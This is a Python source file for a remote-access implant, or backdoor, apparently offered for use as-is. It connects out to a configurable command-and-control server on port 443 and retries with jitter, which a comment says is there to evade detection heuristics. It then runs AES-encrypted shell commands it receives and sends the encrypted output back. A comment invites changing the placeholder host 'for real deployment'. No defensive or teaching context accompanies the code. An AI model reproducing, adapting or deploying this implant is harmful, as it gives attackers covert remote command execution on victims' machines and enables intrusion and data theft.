import socket
import subprocess
import os
import sys
import base64
import time
import random
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes

# Hardcoded details
C2_SERVER = '127.0.0.1' # change for real deployment
C2_PORT = 443
KEY = b'12345678901234567890123456789012' # 32 bytes for AES-256

class Implant:
    def __init__(self, c2_ip, c2_port):
        self.c2_ip = c2_ip
        self.c2_port = c2_port
        self.client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    def encrypt_data(self, data):
        iv = get_random_bytes(16)
        cipher = AES.new(KEY, AES.MODE_CBC, iv)
        encrypted_data = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
        return base64.b64encode(iv + encrypted_data).decode('utf-8')

    def decrypt_data(self, enc_data):
        raw_data = base64.b64decode(enc_data)
        iv = raw_data[:16]
        cipher = AES.new(KEY, AES.MODE_CBC, iv)
        decrypted_data = unpad(cipher.decrypt(raw_data[16:]), AES.block_size)
        return decrypted_data.decode('utf-8')

    def beacon(self):
        while True:
            try:
                self.client.connect((self.c2_ip, self.c2_port))
                break
            except Exception as e:
                # 15% jitter added to the sleep cycle to avoid basic static heuristics
                time.sleep(10 + random.uniform(-1.5, 1.5))
                pass

    def execute_command(self, cmd):
        try:
            if cmd[:2] == 'cd':
                os.chdir(cmd[3:])
                return "Directory changed."
            else:
                proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                output, error = proc.communicate()
                return output.decode('utf-8') + error.decode('utf-8')
        except Exception as e:
            return str(e)

    def listen(self):
        while True:
            try:
                enc_cmd = self.client.recv(4096).decode('utf-8')
                if not enc_cmd:
                    break

                command = self.decrypt_data(enc_cmd)

                if command.lower() == 'exit':
                    break

                result = self.execute_command(command)
                enc_result = self.encrypt_data(result if result else "Command executed.")
                self.client.send(enc_result.encode('utf-8'))
            except Exception as e:
                break
        self.client.close()

if __name__ == '__main__':
    implant = Implant(C2_SERVER, C2_PORT)
    implant.beacon()
    implant.listen()
